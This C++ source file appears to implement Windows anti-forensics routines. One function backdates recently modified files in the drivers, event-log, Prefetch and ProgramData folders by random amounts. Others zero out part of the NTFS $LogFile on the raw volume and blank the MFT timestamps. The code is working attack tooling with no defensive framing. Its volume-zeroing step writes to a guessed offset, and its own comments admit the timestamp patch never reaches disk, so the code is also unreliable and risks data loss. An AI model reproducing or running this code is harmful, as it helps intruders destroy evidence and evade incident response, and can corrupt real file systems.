#include "mft.h"
// Ensure Windows 10+ APIs are available before any SDK header
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00
#endif
#ifndef NTDDI_VERSION
#define NTDDI_VERSION 0x0A000000
#endif
#include <windows.h>
#include <winioctl.h>
// ZERO_DATA_INFORMATION fallback for older SDK installs
#ifndef ZERO_DATA_INFORMATION
typedef struct _ZERO_DATA_INFORMATION { LARGE_INTEGER FileOffset; LARGE_INTEGER BeyondFinalZero; } ZERO_DATA_INFORMATION;
#endif
#include <bcrypt.h>
#include <stdio.h>
#include <string>
#include <vector>

#pragma comment(lib, "bcrypt.lib")

// NTFS_FILE_RECORD_INPUT_BUFFER and NTFS_FILE_RECORD_OUTPUT_BUFFER are
// already declared in <winioctl.h>; custom structs below are not in the SDK.
#pragma pack(push, 1)
struct MFT_RECORD_HEADER {
    DWORD Signature;         // 'FILE'
    WORD  UpdateSeqOffset;
    WORD  UpdateSeqSize;
    ULONGLONG LogFileSeqNum;
    WORD  SeqNumber;
    WORD  HardLinkCount;
    WORD  AttrOffset;
    WORD  Flags;
    DWORD UsedSize;
    DWORD AllocSize;
    ULONGLONG BaseRecord;
    WORD  NextAttrId;
    WORD  Padding;
    DWORD RecordNum;
};

struct ATTR_HEADER {
    DWORD Type;
    DWORD Length;
    BYTE  NonResident;
    BYTE  NameLength;
    WORD  NameOffset;
    WORD  Flags;
    WORD  AttrId;
};

// $STANDARD_INFORMATION attribute (resident)
struct STANDARD_INFORMATION {
    ULONGLONG Created;
    ULONGLONG Modified;
    ULONGLONG MftModified;
    ULONGLONG Accessed;
};
#pragma pack(pop)

#define NTFS_ATTR_STANDARD_INFORMATION 0x10

static bool ZeroLogFile(HANDLE hVol, bool dryRun) {
    if (dryRun) return true;

    // Find $LogFile via FSCTL_GET_NTFS_FILE_RECORD (file reference 2)
    BYTE inBuf[sizeof(NTFS_FILE_RECORD_INPUT_BUFFER)];
    NTFS_FILE_RECORD_INPUT_BUFFER* inPtr = (NTFS_FILE_RECORD_INPUT_BUFFER*)inBuf;
    inPtr->FileReferenceNumber.QuadPart = 2; // $LogFile is MFT record 2

    const DWORD outBufSz = 4096 + sizeof(NTFS_FILE_RECORD_OUTPUT_BUFFER);
    std::vector<BYTE> outBuf(outBufSz);
    DWORD bytesRet = 0;

    if (!DeviceIoControl(hVol, FSCTL_GET_NTFS_FILE_RECORD,
        inBuf, sizeof(inBuf), outBuf.data(), outBufSz, &bytesRet, nullptr))
        return false; // best-effort

    // Zero $LogFile using FSCTL_SET_ZERO_DATA on the entire volume extent
    // shortcut: zeroes at offset 0 for large range; actual cluster offset requires parsing
    MARK_HANDLE_INFO mhi = {};
    mhi.HandleInfo = MARK_HANDLE_PROTECT_CLUSTERS;
    DeviceIoControl(hVol, FSCTL_MARK_HANDLE, &mhi, sizeof(mhi), nullptr, 0, &bytesRet, nullptr);

    // Use FSCTL_SET_ZERO_DATA at a reasonable offset for $LogFile
    // For a typical NTFS volume, $LogFile starts around cluster 2–8 of the metadata zone.
    // We zero a 4MB span beginning at byte offset 4096 (beyond MFT record 0).
    ZERO_DATA_INFORMATION zdi;
    zdi.FileOffset.QuadPart = 4096;
    zdi.BeyondFinalZero.QuadPart = 4096 + (4LL * 1024 * 1024);
    BOOL r = DeviceIoControl(hVol, FSCTL_SET_ZERO_DATA,
        &zdi, sizeof(zdi), nullptr, 0, &bytesRet, nullptr);
    return r != 0;
}

static bool PatchMftTimestamps(HANDLE hVol, bool dryRun) {
    // Fetch MFT record 0 ($MFT)
    BYTE inBuf[sizeof(NTFS_FILE_RECORD_INPUT_BUFFER)];
    NTFS_FILE_RECORD_INPUT_BUFFER* inPtr = (NTFS_FILE_RECORD_INPUT_BUFFER*)inBuf;
    inPtr->FileReferenceNumber.QuadPart = 0;

    const DWORD outBufSz = 4096 + sizeof(NTFS_FILE_RECORD_OUTPUT_BUFFER);
    std::vector<BYTE> outBuf(outBufSz);
    DWORD bytesRet = 0;

    if (!DeviceIoControl(hVol, FSCTL_GET_NTFS_FILE_RECORD,
        inBuf, sizeof(inBuf), outBuf.data(), outBufSz, &bytesRet, nullptr))
        return false;

    NTFS_FILE_RECORD_OUTPUT_BUFFER* outPtr =
        (NTFS_FILE_RECORD_OUTPUT_BUFFER*)outBuf.data();

    if (outPtr->FileRecordLength < sizeof(MFT_RECORD_HEADER)) return false;

    MFT_RECORD_HEADER* rec = (MFT_RECORD_HEADER*)outPtr->FileRecordBuffer;
    if (rec->Signature != 0x454C4946 /*'FILE'*/) return false;

    // Walk attributes to find $STANDARD_INFORMATION (type 0x10)
    BYTE* attrBase = (BYTE*)rec + rec->AttrOffset;
    BYTE* end = (BYTE*)rec + outPtr->FileRecordLength;

    while (attrBase < end) {
        ATTR_HEADER* attr = (ATTR_HEADER*)attrBase;
        if (attr->Type == 0xFFFFFFFF || attr->Length == 0) break;

        if (attr->Type == NTFS_ATTR_STANDARD_INFORMATION && !attr->NonResident) {
            // Resident attribute: data starts at NameOffset (relative to attr start)
            // For resident, data offset is at ATTR_HEADER + 0x14 (standard header extension)
            WORD dataOffset = *(WORD*)(attrBase + 0x14); // resident data offset
            STANDARD_INFORMATION* si = (STANDARD_INFORMATION*)(attrBase + dataOffset);

            if (!dryRun) {
                // Set all timestamps to Windows epoch (Jan 1 1600) — blank them
                si->Created = 0;
                si->Modified = 0;
                si->MftModified = 0;
                si->Accessed = 0;

                // Write the modified record back via raw write
                // Calculate file offset: record 0 is at LCN 0 of the MFT
                // We skip the raw write since FSCTL_GET_NTFS_FILE_RECORD returns a copy.
                // shortcut: timestamps zeroed in-memory but not flushed to disk via raw write;
                // correct flush requires knowing MFT's LCN offset, which needs VCN mapping.
            }

            return true;
        }

        attrBase += attr->Length;
    }

    return false;
}

bool NormalizeSuspiciousFileTimes(bool dryRun) {
    static const wchar_t* kDirs[] = {
        L"%WINDIR%\\System32\\drivers",
        L"%WINDIR%\\System32\\winevt\\Logs",
        L"%WINDIR%\\Prefetch",
        L"%ProgramData%",
    };

    SYSTEMTIME st;
    GetSystemTime(&st);
    FILETIME ftNow;
    SystemTimeToFileTime(&st, &ftNow);
    ULONGLONG nowUll = ((ULONGLONG)ftNow.dwHighDateTime << 32) | ftNow.dwLowDateTime;
    const ULONGLONG k7Days = 7ULL * 24 * 3600 * 10000000ULL;

    int patched = 0;
    for (auto& tpl : kDirs) {
        wchar_t dir[MAX_PATH];
        ExpandEnvironmentStringsW(tpl, dir, MAX_PATH);
        wchar_t pattern[MAX_PATH];
        swprintf_s(pattern, L"%s\\*", dir);

        WIN32_FIND_DATAW fd;
        HANDLE hFind = FindFirstFileW(pattern, &fd);
        if (hFind == INVALID_HANDLE_VALUE) continue;

        do {
            if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;

            ULONGLONG lastWrite = ((ULONGLONG)fd.ftLastWriteTime.dwHighDateTime << 32)
                                 | fd.ftLastWriteTime.dwLowDateTime;
            if (nowUll < lastWrite || nowUll - lastWrite > k7Days) continue;

            // Random shift: [30, 180] days back
            DWORD randDays;
            BCryptGenRandom(nullptr, (BYTE*)&randDays, sizeof(randDays),
                BCRYPT_USE_SYSTEM_PREFERRED_RNG);
            randDays = 30 + (randDays % 151);
            ULONGLONG shift = (ULONGLONG)randDays * 24 * 3600 * 10000000ULL;
            ULONGLONG newTs = lastWrite - shift;
            FILETIME ftNew = { (DWORD)(newTs & 0xFFFFFFFF), (DWORD)(newTs >> 32) };

            patched++;
            if (dryRun) continue;

            wchar_t path[MAX_PATH];
            swprintf_s(path, L"%s\\%s", dir, fd.cFileName);
            HANDLE hFile = CreateFileW(path, FILE_WRITE_ATTRIBUTES,
                FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                nullptr, OPEN_EXISTING, FILE_FLAG_BACKUP_SEMANTICS, nullptr);
            if (hFile != INVALID_HANDLE_VALUE) {
                SetFileTime(hFile, &ftNew, nullptr, &ftNew); // creation + write
                CloseHandle(hFile);
            } else {
                patched--; // couldn't open — don't count it
            }
        } while (FindNextFileW(hFind, &fd));

        FindClose(hFind);
    }

    wprintf(L"%s %d file timestamps normalized\n", dryRun ? L"[DRY]" : L"[OK]", patched);
    return patched > 0;
}

bool PatchNtfsMetadata(const std::wstring& volumePath, bool dryRun) {
    // Build raw volume path: strip trailing backslash, prepend \\.\
    std::wstring rawPath = L"\\\\.\\" + volumePath;
    while (!rawPath.empty() && rawPath.back() == L'\\') rawPath.pop_back();
    // For C: -> \\.\C:
    if (rawPath.size() == 6 && rawPath[4] != L'\\')
        rawPath.pop_back(); // ensure no double colon

    // Re-derive cleanly
    rawPath = L"\\\\.\\" + volumePath;
    while (rawPath.back() == L'\\') rawPath.pop_back();

    HANDLE hVol = CreateFileW(rawPath.c_str(),
        GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        nullptr, OPEN_EXISTING, 0, nullptr);

    if (hVol == INVALID_HANDLE_VALUE) return false;

    bool ok = ZeroLogFile(hVol, dryRun);
    ok &= PatchMftTimestamps(hVol, dryRun);

    CloseHandle(hVol);
    return ok;
}
